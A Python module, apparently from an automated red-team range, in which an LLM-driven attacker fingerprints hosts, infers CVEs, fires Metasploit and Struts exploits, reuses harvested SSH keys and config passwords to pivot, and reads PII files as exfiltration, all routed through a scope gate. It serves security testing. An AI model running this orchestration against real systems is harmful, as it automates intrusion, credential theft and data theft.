"""Red arsenal — the shared ArsenalDriver weapon orchestration (M1.4 split of live_red.py).

ArsenalDriver holds red's earned state and exposes the arsenal steps (fingerprint, infer CVE,
fire_entry, fire_lateral, recon_from, probe_oos, exfil, fingerprint_auto, earned_exec), each calling
an existing single-source primitive. MSF integration (gated_msf_exploit, live_msf) lives here.
Extracted VERBATIM from swarm/live_red.py. Layer 1: imports the red_adapters primitives."""
import hashlib
import re
import sys
import threading
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from swarm import spine  # noqa: E402

# M6.4 — one msfrpcd handles ALL workers: a module-level lock serializes gated_msf_exploit so N
# concurrent RedWorker threads (red_worker_pool) never race the shared MSF daemon. A worker acquires it
# before firing an exploit and releases after. (The hash chain is already the write serialization point;
# this adds the MSF-session serialization the shared daemon needs.)
_MSF_LOCK = threading.Lock()
from swarm.red_adapters import (_docker_sh, own_ips, scan_subnet, fast_web_sweep,  # noqa: E402
                                pick_fingerprint_port, WEB_ENTRY_PORTS,
                                _user_from_key_path, _split_user_pass)


class ArsenalDriver:
    """The SHARED arsenal orchestration (INCREMENT 1: used by build_agent_tools; INCREMENT 2
    collapses live_frontier_executors onto it). Holds red's earned state — shells / observed_fp /
    msf_sessions — keyed by gate._canonicalize(target), and exposes the arsenal steps, each of
    which CALLS an existing single-source primitive (no reimplementation):

      fingerprint -> live_fingerprint.fingerprint_service   (red's OWN observation)
      infer       -> the injected vector planner (live_vector.make_llm_vector_planner)  (red infers
                     the CVE from its own fingerprint — the entry CVE is NEVER handed in)
      fire_entry  -> live_weapon.fire_vector (struts keeps the out-of-band real_struts_foothold)
      fire_lateral-> live_lateral.lateral_exploit, then cred_pivot FALL-THROUGH if creds exist
      exfil       -> byte-grounded read (live_pivot.exfil / earned-shell cat + crown_data PII)

    `vector_planner` is `plan(targets)->[{i,ip,fingerprint,cves,why}]`; None => no inference (the
    caller falls back to foothold_fn / a labeled SIMULATED stub). `response_weapons` is the
    fire_vector response-channel map (None => fire_vector's own ARSENAL)."""
    def __init__(self, log, gate, adapter, *, vector_planner=None, msf=None, response_weapons=None):
        self.log, self.gate, self.adapter = log, gate, adapter
        self.vector_planner, self.msf, self.response_weapons = vector_planner, msf, response_weapons
        self.shells = {}          # canon host -> earned command channel (exec_fn)
        self.observed_fp = {}     # canon host -> fingerprint_service dict (red's own observation)
        self.msf_sessions = {}    # canon host -> msf session_id
        self.discovered_from = {} # canon host -> (vantage foothold, reachable ip) it was first seen from
        self.harvested_creds = [] # reusable creds red HARVESTED on owned footholds (per-target pivot)
        self._tried_creds = {}    # canon host -> (frozenset of cred-sigs tried, len(shells) then) — loop curb
        self._tried_entry = {}    # canon host -> set of (cve, module) MSF weapons already fired-and-failed

    def fingerprint(self, ip, port, *, vantage_container):
        """REAL HTTP fingerprint of `ip` over `vantage_container`'s shell; store + log what red
        observed. Never injects a CVE or ground truth."""
        from swarm import live_fingerprint
        from swarm.gate import OutOfScope
        key = self.adapter.canon(ip)

        def _do():                        # the real HTTP read, performed ONLY on a gate.allow
            run_cmd = _docker_sh(vantage_container)   # the vantage channel is built + used INSIDE the
            try:                                      # dispatch tool_fn, so the effect never escapes the gate
                return live_fingerprint.fingerprint_service(run_cmd, ip, port)
            except Exception:             # noqa: BLE001
                return {"port": port, "status": None, "server": ""}
        # HIGH-1 (2026-10-29 audit): the fingerprint is an effectful recon READ of a target, so it is
        # gate-dispatched like every other move — an out-of-scope ip (the LLM can aim t_fingerprint at
        # any ip) is blocked + witnessed, never probed, instead of the old ungated run_effect.
        try:
            fp = self.gate.dispatch("red", "recon", ip, _do,
                                    meta={"mv_kind": "fingerprint", "technique": "T1046",
                                          "dst_ip": ip, "port": port})
        except OutOfScope:
            self.log.append("red", "fingerprint", {"target": key, "port": port, "blocked": True,
                            "server": "", "status": None})
            return {"port": port, "status": None, "server": "", "blocked": True}
        if fp.get("server") or fp.get("status"):
            self.observed_fp[key] = fp
        else:
            self.observed_fp.setdefault(key, fp)
        self.log.append("red", "fingerprint", {"target": key, "port": port,
                        "server": (fp.get("server") or "")[:120], "status": fp.get("status")})
        return fp

    def _infer_cves(self, ip):
        """Red's OWN CVE inference from the fingerprint IT observed (summarize(observed_fp)) — the
        planner prompt carries only red's observation (live_vector self-tests the no-leak invariant).
        Returns the de-duplicated CVE list (possibly empty => red inferred nothing: honest)."""
        from swarm import live_fingerprint
        if self.vector_planner is None:
            return []
        fp = self.observed_fp.get(self.adapter.canon(ip)) or {}
        summary = live_fingerprint.summarize(fp) if (fp.get("server") or fp.get("status")) else ""
        from swarm.live_agent import MapBlindViolation as _MBV
        from swarm.llm import BudgetExceeded as _BE, LLMError as _LLME
        try:
            plan = self.vector_planner([{"ip": ip, "fingerprint": summary}])
        except (_MBV, _BE, _LLME):
            # audit-3 H4: a map-blind rail violation, a budget abort, or a strict-router error is NOT a
            # red capability failure — it must PROPAGATE to the engine's top-level handling (a
            # MapBlindViolation aborts the episode with red.map_blind_violation; BudgetExceeded unwinds
            # to 'aborted: budget'; a strict-router error fails as on the single-tool path), never be
            # swallowed into foothold_failed and scored as red inferring nothing (P1.6 holds on this path too).
            raise
        except Exception as e:        # noqa: BLE001
            self.log.append("red", "foothold_failed", {"dst": ip,
                            "reason": f"vector planner error: {type(e).__name__}"})
            return []
        cves = []
        for row in (plan or []):
            for c in (row.get("cves") or []):
                if c not in cves:
                    cves.append(c)
        return cves

    def fire_entry(self, ip, *, entry_port):
        """ENTRY foothold via the arsenal: infer the CVE from red's own fingerprint, then fire —
        (1) a live MSF session module, (2) the struts out-of-band real_struts_foothold special-case
        (CVE-2017-5638), (3) a response-channel weapon (fire_vector). No weapon lands => honest
        foothold_failed. On success the entry's earned shell is recorded. Returns {grounded,exec,blocked}."""
        from swarm import live_weapon, live_agent
        from swarm.gate import OutOfScope as _OOS
        from swarm.msf import gated_msf_exploit
        from swarm import live_msf
        key = self.adapter.canon(ip)
        if key in self.shells:
            return {"grounded": True, "exec": self.shells[key], "blocked": False}
        fp = self.observed_fp.get(key) or {}
        cves = self._infer_cves(ip)
        if not cves:
            self.log.append("red", "foothold_failed", {"dst": ip,
                            "fingerprint": (fp.get("server") or "")[:120],
                            "reason": "no CVE inferred from the entry's fingerprint"})
            return {"grounded": False, "exec": None, "blocked": False}
        container = self.adapter.container_for(ip)
        for cve in cves:
            try:
                if self.msf and self.msf.get("client"):
                    try:
                        for module, _rank in live_msf.confirm_vector(self.msf["client"], cve):
                            if (cve, module) in self._tried_entry.get(key, set()):
                                continue                      # don't re-fire a weapon that already failed here
                            _opts = dict(self.msf.get("options", {}))
                            _turi = live_msf.targeturi_for(module)   # vetted image's app root (not the module default)
                            if _turi and "TARGETURI" not in _opts:
                                _opts["TARGETURI"] = _turi
                            with _MSF_LOCK:   # M6.4 — serialize the shared msfrpcd across N workers
                                hit = gated_msf_exploit(self.gate, self.log, "red", key,
                                                        client=self.msf["client"], module=module,
                                                        rhost=ip, rport=entry_port,
                                                        options=_opts,
                                                        cve=cve, src_ip="red", state="foothold",
                                                        raise_on_block=True)
                            if hit:
                                sid = hit["session_id"]
                                self.shells[key] = self._gated_shell(
                                    key, (lambda c, _s=sid: self.msf["client"].session_execute(_s, c)),
                                    rport=entry_port)
                                self.msf_sessions[key] = sid
                                return {"grounded": True, "exec": self.shells[key], "blocked": False}
                            self._tried_entry.setdefault(key, set()).add((cve, module))   # failed — don't repeat it
                    except _OOS:
                        return {"grounded": False, "exec": None, "blocked": True}
                    except Exception as e:    # noqa: BLE001
                        self.log.append("red", "foothold.msf_defer",
                                        {"cve": cve, "reason": f"{type(e).__name__}: {e}"[:160]})
                if cve == "CVE-2017-5638":    # struts: out-of-band marker confirm (special channel)
                    url = f"http://{ip}:{entry_port}/"
                    rce = live_agent.real_struts_foothold(self.log, self.gate, target_url=url,
                                                          container=container, scope_target=ip, src="red")
                    if rce:
                        self.shells[key] = self._run_command_channel(url, key, rport=entry_port)
                        return {"grounded": True, "exec": self.shells[key], "blocked": False}
                    continue
                if cve in live_weapon.ARSENAL:    # response-channel weapon (fire_vector grounds on real RCE)
                    res = live_weapon.fire_vector(cve, target=ip, rhost=ip, rport=entry_port,
                                                  pub_host=ip, pub_port=entry_port, gate=self.gate,
                                                  log=self.log, msf=self.msf,
                                                  response_weapons=self.response_weapons)
                    if res.get("grounded") and res.get("exec"):
                        self.shells[key] = res["exec"]
                        if res.get("session_id") is not None:
                            self.msf_sessions[key] = res["session_id"]
                        return {"grounded": True, "exec": res["exec"], "blocked": False}
            except _OOS:
                return {"grounded": False, "exec": None, "blocked": True}
            except Exception as e:            # noqa: BLE001
                self.log.append("red", "foothold_failed", {"dst": ip, "cve": cve,
                                "reason": f"attempt error: {type(e).__name__}"})
                continue
        self.log.append("red", "foothold_failed", {"dst": ip, "cves_tried": cves,
                        "fingerprint": (fp.get("server") or "")[:120],
                        "reason": "no inferred weapon landed on the entry"})
        return {"grounded": False, "exec": None, "blocked": False}

    def _run_command_channel(self, url, host, rport=0):
        """An earned struts/HTTP-RCE shell on `host`: EVERY command re-enters gate.dispatch (A3),
        and the run_command effect runs ONLY inside the dispatch tool_fn `_run` (so a static
        reachability oracle sees no red-reachable effect outside the gate)."""
        from swarm import exploit as _exploit_mod

        def channel(cmd):
            def _run():
                return _exploit_mod.run_command(cmd, target=url, timeout=60) or ""
            return self.gate.dispatch("red", "run_command", host, _run, command=cmd,
                                      meta=spine.coords("red", host, rport, "T1059"))
        return channel

    def _gated_shell(self, host, raw, rport=0):
        """Wrap an earned command channel `raw(cmd)->out` (e.g. an MSF session_execute) so every
        post-exploitation command re-enters gate.dispatch on `host` first (A3 acceptance 2)."""
        def channel(cmd):
            def _run():
                return raw(cmd)
            return self.gate.dispatch("red", "run_command", host, _run, command=cmd,
                                      meta=spine.coords("red", host, rport, "T1059"))
        return channel

    @staticmethod
    def _cred_sig(c):
        return (c.get("key_path"), c.get("login_user"), c.get("password"))

    def _cred_prov(self, c):
        """A stable, NON-SECRET novelty marker for a credential: its sig hashed, so the password
        never enters the chain. Tags each cred_pivot so the degeneracy detector counts DISTINCT
        harvested creds as novelty (an exhaustive spray red's curb already bounds), not a dead loop;
        re-trying the SAME cred carries the same marker and still counts."""
        return hashlib.sha256(repr(self._cred_sig(c)).encode()).hexdigest()[:12]

    def fire_lateral(self, ip, *, dst_port=None, vantage_key=None):
        """INNER hop with a per-host LOOP CURB. Re-attempting a host with NOTHING NEW to bring — no
        credential that was not already tried ON THAT HOST, and no new foothold/vantage owned since —
        is a dead end that re-fires the same ssh/weapon and burns the turn (the fix5/clean2 loop:
        cred_pivot->wks-01 xN against a host red has no valid cred for). Short-circuit it with an
        HONEST `exhausted` signal so red moves on. A genuinely UNTRIED credential (a fresh harvest)
        or a new vantage clears it and is tried exactly once — nothing hidden, the host was truly
        attempted and failed. (Counting creds alone wasn't enough: red's cred set grew with each
        harvest, so a count check re-fired every time; this keys on the cred SET tried per host.)"""
        key = self.adapter.canon(ip)
        if key in self.shells:
            return {"grounded": True, "exec": self.shells[key], "blocked": False}
        avail = frozenset(self._cred_sig(c) for c in self._pivot_candidates())
        vant_n = len(self.shells)
        tried = self._tried_creds.get(key)
        if tried is not None and avail <= tried[0] and vant_n == tried[1]:
            self.log.append("red", "lateral_skipped",
                            {"dst": key, "reason": "exhausted: no untried credential for this host "
                             "and no new vantage since the last attempt"})
            return {"grounded": False, "exec": None, "blocked": False, "exhausted": True}
        r = self._fire_lateral_inner(ip, key, dst_port=dst_port, vantage_key=vantage_key)
        if not r.get("grounded") and not r.get("blocked"):
            prev = self._tried_creds.get(key, (frozenset(), -1))
            self._tried_creds[key] = (prev[0] | avail, vant_n)   # remember what was tried on this host
        return r

    def _fire_lateral_inner(self, ip, key, *, dst_port=None, vantage_key=None):
        """The weapon-per-hop + credential-pivot fall-through (unchanged); fire_lateral wraps it with
        the loop curb and the `exhausted` bookkeeping."""
        from swarm import live_lateral
        vant = (self.discovered_from.get(key, (None, None))[0]
                or vantage_key or self.adapter.pivot_from(key))
        fp = self.observed_fp.get(key) or {}
        port = fp.get("port") or self.adapter.port_for(key) or dst_port or 80
        if vant is not None and vant in self.shells:
            res = live_lateral.lateral_exploit(self.gate, self.log, actor="red", src_name=vant,
                                               dst_name=key, dst_ip=ip, dst_port=port, fingerprint=fp,
                                               msf=self.msf, planner=self.vector_planner,
                                               exec_fn=self.shells[vant])
            if res.get("grounded"):
                self.shells[key] = res["exec"]
                if res.get("session_id") is not None:
                    self.msf_sessions[key] = res["session_id"]
                return {"grounded": True, "exec": res["exec"], "blocked": False}
            if res.get("blocked"):
                return {"grounded": False, "exec": None, "blocked": True}
            return self._cred_fallback(ip, key, vant, no_vantage=False)
        return self._cred_fallback(ip, key, vant, no_vantage=True)

    def ingest_loot(self, harvest, *, host=None):
        """Fold a real post-ex harvest (live_postex.enumerate_and_harvest) into red's reusable
        credential set, so the next pivot PIVOTS WITH THE HARVESTED cred rather than a static
        default. Each harvested private key is reused with its OWN owning user (from the key path);
        each harvested config password (the db_cred=… the foothold held) is reused as a password
        candidate with the users red actually knows. This is the DRY-proven loot-reuse, live.

        `host` (optional) is the owned foothold the harvest ran on — attached to each parsed cred
        as its PROVENANCE, so a downstream legible inventory can tell red where this credential
        came from without naming anything else (no dba01/target/forbidden-host reference)."""
        seed = self.adapter.creds or {}
        ssh_client = seed.get("ssh_client")
        # Delta 2 — the targets the owned host's ~/.ssh/config NAMED (IP / config-local alias only).
        # Attached to each harvested ssh key so the pivot executor can try the cred that NAMES a target
        # FIRST, instead of spraying every held cred (Incalmo's credential.host_ip).
        _ssh_targets = harvest.get("ssh_targets") or []
        for kp in (harvest.get("ssh_key_paths") or []):
            user = _user_from_key_path(kp)
            if user:
                # Provenance: "ssh private key at <path> on <host>" — a parsed, named fact the
                # inventory surfaces (the key path alone, without this annotation, is noise in a
                # grep blob). `source_kind` lets the inventory group by credential class.
                self._add_harvested({"key_path": kp, "login_user": user,
                                     "source_kind": "ssh_key",
                                     "source_host": host,
                                     "targets": _ssh_targets,
                                     "source_detail": f"ssh private key at {kp}"})
        users = [u for u in dict.fromkeys(
            [c.get("login_user") for c in self.harvested_creds] + [seed.get("login_user")]) if u]
        for sec in (harvest.get("secrets") or []):
            val = sec.get("value")
            if not val:
                continue
            key = sec.get("key")                             # the CONFIG KEY red harvested (e.g. db_cred)
            # a `user:pass` value carries the login user TOO — split it so red pivots with the
            # HARVESTED user+password (closes the map-blind gap where the DB user was handed in).
            u, p = _split_user_pass(val)
            if u:
                self._add_harvested({"login_user": u, "password": p, "ssh_client": ssh_client,
                                     "source_kind": "config_cred",
                                     "source_host": host,
                                     "source_detail": (f"config entry key={key}" if key
                                                       else "config entry (parsed user:pass)"),
                                     "source_key": key})
            # also try the raw value as a bare password with every user red already knows (covers a
            # value that is a plain password, not user:pass).
            for ku in users:
                self._add_harvested({"login_user": ku, "password": val, "ssh_client": ssh_client,
                                     "source_kind": "config_cred",
                                     "source_host": host,
                                     "source_detail": (f"config entry key={key}" if key
                                                       else "config entry (bare secret)"),
                                     "source_key": key})

    def _add_harvested(self, cred):
        k = (cred.get("key_path"), cred.get("login_user"), cred.get("password"))
        if k != (None, None, None) and not any(
                (c.get("key_path"), c.get("login_user"), c.get("password")) == k
                for c in self.harvested_creds):
            self.harvested_creds.append(cred)

    def _pivot_candidates(self):
        """Ordered, de-duplicated credential candidates for a pivot: red's HARVESTED creds first
        (discovered on owned footholds — key owner read off the path, harvested config password),
        then the adapter's seed cred (the dropped-client transport + any harness-staged cred, the
        last resort). A missing key AND missing password is not a usable candidate."""
        out, seen = [], set()

        def _add(c):
            if not c:
                return
            k = (c.get("key_path"), c.get("login_user"), c.get("password"))
            if k not in seen and (c.get("key_path") or c.get("password")):
                seen.add(k)
                out.append(c)
        for c in self.harvested_creds:
            _add(c)
        _add(self.adapter.creds)
        return out

    def _cred_fallback(self, ip, key, vant, *, no_vantage):
        """The credential-pivot modality (unified) the weapon lateral falls through to. Tries red's
        HARVESTED creds PER TARGET first (the key's owning user, a harvested config password), then
        the dropped-client seed cred — first authenticated login wins. With no candidates at all
        (frontier, creds=None) there is NO fall-through: a missing earned vantage is the honest
        'no earned vantage' lateral_failed; a weapon tried-and-missed was already logged by
        lateral_exploit. The arsenal rewrite's single static cred (login_user=dbadmin everywhere)
        failed real pivots on `Permission denied` against a host owned by a different user."""
        from swarm import live_pivot
        candidates = self._pivot_candidates()
        if not candidates:
            if no_vantage:
                self.log.append("red", "lateral_failed",
                                {"dst": key, "reason": f"no earned vantage ({vant!r})"})
            return {"grounded": False, "exec": None, "blocked": False}
        # Delta 2 — a cred that NAMES this target (an IP / config-local alias read from the owned host's
        # ~/.ssh/config) is tried FIRST, instead of spraying every held cred (Incalmo matches the cred to
        # the host it names). A cred with no named target keeps its existing harvested-first order (stable).
        def _names_target(c):
            return any((t.get("target_ip") == ip) or (t.get("target_alias") == ip)
                       for t in (c.get("targets") or []))
        candidates = sorted(candidates, key=lambda c: 0 if _names_target(c) else 1)
        # The ssh ORIGINATES from the vantage container (cred_pivot runs `ssh` IN src_container), so
        # the pivot must launch from the adjacent owned foothold that has a route onto the target's
        # segment — NOT always the entry. The old `container_for(ip)` was entry-pinned (it ignored
        # its arg and returned the entry), so every hop ssh'd from web01, which has no route past the
        # first segment: the second composed hop (dba01->db-bastion over mgmt) could never leave the
        # ground. Fall back to the entry only when red has no earned vantage for this host.
        src_container = (self.adapter.vantage_container(vant) if vant
                         else self.adapter.container_for(ip))
        for cred in candidates:
            r = live_pivot.cred_pivot(self.log, self.gate, "red", vant or "entry",
                                      src_container, cred.get("key_path"),
                                      cred.get("login_user"), ip, ip,
                                      password=cred.get("password"), ssh_client=cred.get("ssh_client"),
                                      provenance=self._cred_prov(cred))
            if r is True:
                return {"grounded": True, "exec": None, "blocked": False}
            if r == "blocked":
                return {"grounded": False, "exec": None, "blocked": True}
            # else: this cred was rejected (pivot_failed already logged) — try the next candidate
        self.log.append("red", "lateral_failed", {"dst": key,
                        "reason": "no inferred weapon landed and no harvested/seed credential authenticated"})
        return {"grounded": False, "exec": None, "blocked": False}

    # ── frontier-path arsenal steps (INCREMENT 2): MOVED VERBATIM from live_frontier_executors,
    #    chain-access replaced by adapter calls; state keyed by gate._canonicalize. ──
    def _attacker_reachable(self, tgt):
        """True iff `tgt` is an IP on the attacker-adjacent entry subnet — the only vantage the
        attacker box has a route to."""
        import ipaddress as _ipa
        try:
            return _ipa.ip_address(str(tgt)) in _ipa.ip_network(self.adapter.entry_net, strict=False)
        except Exception:                 # noqa: BLE001
            return False

    def _vantage_run_cmd(self, tgt):
        """Pick the earned vantage with a ROUTE to `tgt`: the attacker box (sh) for an attacker-
        reachable target, else the DEEPEST owned foothold (bash). Shared by live fingerprinting and
        the earned-exec channel — one vantage rule, one effect path (run_effect)."""
        if self._attacker_reachable(tgt):
            return _docker_sh(self.adapter.attacker_container, "sh"), "attacker"
        owned = [h for h in self.shells if self.adapter.container_for(h)]
        if owned:
            vant = max(owned, key=lambda h: self.adapter.depth(h))
            return _docker_sh(self.adapter.container_for(vant), "bash"), vant
        return _docker_sh(self.adapter.attacker_container, "sh"), "attacker(no-foothold)"

    def observe(self, env=None, target=None):
        """Initial attacker-net scan + per-host HTTP fingerprint (red's own observation). Returns
        the sorted reachable IPs. (Verbatim move of live_frontier_executors.observe.)"""
        import ipaddress as _ipa
        from swarm import live_fingerprint, live_recon
        if target is None:
            a = self.adapter
            base = _ipa.ip_network(a.entry_net)
            gw = str(base.network_address + 1)
            excl = own_ips(a.attacker_container, gate=a.gate, host=a.canon(a.attacker_container)) | {gw}
            # HIGH-1 (2026-10-29 audit): gate the sweep's target set FIRST. Any out-of-scope host in
            # the swept range is blocked + dropped by drop_oos (witnessed, never probed); in-scope +
            # empty ips flow into one batched connect-scan, and reveal_real gates the responders below.
            cand = [str(base.network_address + i) for i in range(1, 17)
                    if str(base.network_address + i) not in excl]
            # #2 (2026-11-07): this is ALWAYS red's own attacker/C2 segment — never scan it blind.
            # Keep only the gate-in-scope entry host(s) via a non-logging scope check; red's C2 infra +
            # empty space are dropped silently (no junk gate.block recon on red's own subnet).
            cand = [ip for ip in cand if a.gate.allows(ip, "red")]
            seen = scan_subnet(a.attacker_container, a.entry_net, WEB_ENTRY_PORTS, ips=cand)
            ash = _docker_sh(a.attacker_container, "sh")
            banners = {}
            for ip, prts in seen.items():
                port = pick_fingerprint_port(prts)       # fingerprint the web port, not :22 (prts[0])
                try:
                    fp = live_fingerprint.fingerprint_service(ash, ip, port)
                except Exception:                 # noqa: BLE001
                    fp = {"port": port, "status": None, "server": ""}
                self.observed_fp.setdefault(a.canon(ip), fp)
                if fp.get("server"):
                    banners[ip] = fp["server"]
            live_recon.reveal_real(self.log, self.gate, "red", "attacker", a.attacker_container,
                                   [(ip, ip, prts) for ip, prts in seen.items()], banners=banners)
            return sorted(seen)
        return []

    def recon_from(self, env, move):
        """Inner discovery from a foothold vantage (bash /dev/tcp sweep) + per-host fingerprint +
        crown-data detection. (Verbatim move of live_frontier_executors._recon_from.)"""
        import ipaddress as _ipa
        from swarm import live_recon
        a = self.adapter
        foothold = move["target"]
        if not env.hosts.get(foothold, {}).get("infected"):
            return []
        fname = a.canon(foothold)
        scan_c = a.container_for(fname)
        own = own_ips(scan_c, gate=a.gate, host=fname)
        banners = {}
        for net in a.inner_subnets():
            base_net = _ipa.ip_network(net)
            gw = str(base_net.network_address + 1)
            # HIGH-1 (2026-10-29 audit): block + drop any out-of-scope host in this inner range BEFORE
            # the banner grab, so the sweep reaches no oos host; reveal_real gates the in-scope ones.
            cand = [str(base_net.network_address + i) for i in range(1, 255)]
            cand = [ip for ip in cand if ip not in own | {gw}]
            cand = live_recon.drop_oos(self.log, self.gate, "red", cand)
            for ip, banner in fast_web_sweep(scan_c, net, ips=cand).items():
                banners[ip] = banner
        _known = set()
        for _fp in self.observed_fp.values():
            for _tok in re.findall(r"[A-Za-z][A-Za-z\-]{2,}", (_fp.get("server") or "")):
                _known.add(_tok.lower())
        inner = sorted(banners, key=lambda ip: (0 if any(
            p in (banners.get(ip) or "").lower() for p in _known) else 1, ip))
        for ip in inner:
            port = 8080 if "Coyote" in banners.get(ip, "") or "jetty" in banners.get(ip, "").lower() else 80
            self.observed_fp.setdefault(a.canon(ip), {"port": port, "status": 200,
                                                      "server": banners.get(ip, "")})
        live_recon.reveal_real(self.log, self.gate, "red", foothold, scan_c,
                               [(ip, ip, [80, 8080]) for ip in inner], banners=banners)
        crown_name = a.crown_id()
        for ip in inner:
            cn = a.canon(ip)
            if cn != fname and a.knows(cn):
                self.discovered_from.setdefault(cn, (fname, ip))
        if any(a.canon(ip) == crown_name for ip in inner):
            self.log.append("red", "discovery", {"source": "foothold-enum", "kind": "crown_data",
                            "host": crown_name})
        return inner

    def probe_oos(self, move):
        """The free-pick OOS candidate realized as a REAL gate-denied lateral — the floor test
        (oos_executed stays 0). (Verbatim move of live_frontier_executors._pivot.)"""
        from swarm import live_lateral
        from swarm.gate import OutOfScope as _OOS
        a = self.adapter
        dst, src = move["target"], move.get("from")
        vant = (a.canon(src) if src and a.canon(src) in self.shells
                else a.crown_id() if a.crown_id() in self.shells
                else a.entry_id() if a.entry_id() in self.shells else None)
        if vant is None:
            self.log.append("red", "pivot_failed", {"dst": dst, "reason": "no earned shell to pivot from"})
            return False
        try:
            dn = a.canon(dst)
            res = live_lateral.lateral_exploit(
                self.gate, self.log, actor="red", src_name=vant, dst_name=dn, dst_ip=dst,
                dst_port=80, fingerprint=self.observed_fp.get(dn) or {}, msf=self.msf,
                planner=self.vector_planner, exec_fn=self.shells[vant])
            return "blocked" if res.get("blocked") else bool(res.get("grounded"))
        except _OOS:
            return "blocked"

    def exfil(self, move):
        """Byte-grounded exfil: read loot_path over the crown's earned shell, GROUND on real PII
        (crown_data.looks_like_pii). (Verbatim move of live_frontier_executors._exfil.)"""
        from swarm.gate import OutOfScope as _OOS
        a = self.adapter
        crown = move["target"]
        cn = a.canon(crown)
        if cn not in self.shells:
            self.log.append("red", "exfil_failed", {"dst": crown, "reason": "crown not yet compromised"})
            return None

        def _do():
            from swarm import crown_data, canary
            out = self.shells[cn](f"cat {a.loot_path}") or ""
            if not crown_data.looks_like_pii(out):
                self.log.append("red", "exfil_empty", {"dst": cn, "bytes": len(out)})
                return None
            pii = crown_data.count_pii(out)
            tok = canary.plant(a.seed)
            self.log.append("red", "crown.access", {"host": cn, "dataset": "customer_pii_records",
                            "account_refs": pii["account_refs"], "sensitive_data": True,
                            "canary": tok if tok in out else None})
            c = spine.confirm(self.log, "exfil", cn, observed_by="crown-shell", simulated=False,
                              method="exploit-per-hop:read-pii", marker_confirmed=True,
                              marker_output=out[:160])
            spine.mutate(self.log, "red", "exfil", cn, via_confirm=c["seq"], src=cn,
                         via="exploit-per-hop", nbytes=len(out), account_refs=pii["account_refs"])
            return out
        try:
            return self.gate.dispatch("red", "exfiltrate", cn, _do,
                                      meta=spine.coords(cn, crown, a.port_for(cn) or 80, "T1041"))
        except _OOS:
            self.log.append("red", "gate.block", {"tool": "exfiltrate", "target": cn,
                                                   "reason": "out-of-scope"})
            return None

    def earned_exec(self, command, target):
        """Red's EARNED free-form command channel (for swarm.authoring): run `command` over the
        vantage that can reach `target`, through the one effect path. (Verbatim move of _earned_exec.)"""
        run_cmd, _vantage = self._vantage_run_cmd(target)
        return run_cmd(command)

    def fingerprint_auto(self, env=None, **kw):
        """Vantage-aware re-fingerprint: inner host over its earned-foothold shell, entry over the
        attacker box; refresh observed_fp. (Verbatim move of live_frontier_executors._fingerprint.)"""
        from swarm import live_fingerprint
        a = self.adapter
        tgt = kw.get("ip") or kw.get("target") or kw.get("host")
        if not tgt:
            return {"fingerprint": "", "note": "no target given"}
        name = a.canon(tgt)
        # Reuse a previously-OBSERVED port only if it actually yielded a banner; otherwise choose an
        # HTTP port among the host's declared ports so a web service is fingerprinted at its web port,
        # not at :22 (which the service-aware fingerprint would correctly refuse to HTTP-probe).
        _prev = self.observed_fp.get(name) or {}
        port = ((_prev.get("port") if _prev.get("server") else None)
                or pick_fingerprint_port([p for p in (a.port_for(name), a.entry_port) if p],
                                         default=a.entry_port or 80))
        run_cmd, vantage = self._vantage_run_cmd(tgt)
        try:
            fp = live_fingerprint.fingerprint_service(run_cmd, tgt, port)
        except Exception:                 # noqa: BLE001
            fp = {"port": port, "status": None, "server": ""}
        if fp.get("server") or fp.get("status"):
            self.observed_fp[name] = fp
        else:
            fp = fp or {}
            fp.setdefault("note", f"no banner over {vantage} vantage (service down or no HTTP)")
        self.log.append("red", "fingerprint", {"target": name, "port": port, "vantage": vantage,
                        "server": (fp.get("server") or "")[:120], "status": fp.get("status")})
        return {"fingerprint": live_fingerprint.summarize(fp) if fp.get("server") or fp.get("status") else "",
                "server": fp.get("server", ""), "status": fp.get("status"), "vantage": vantage}
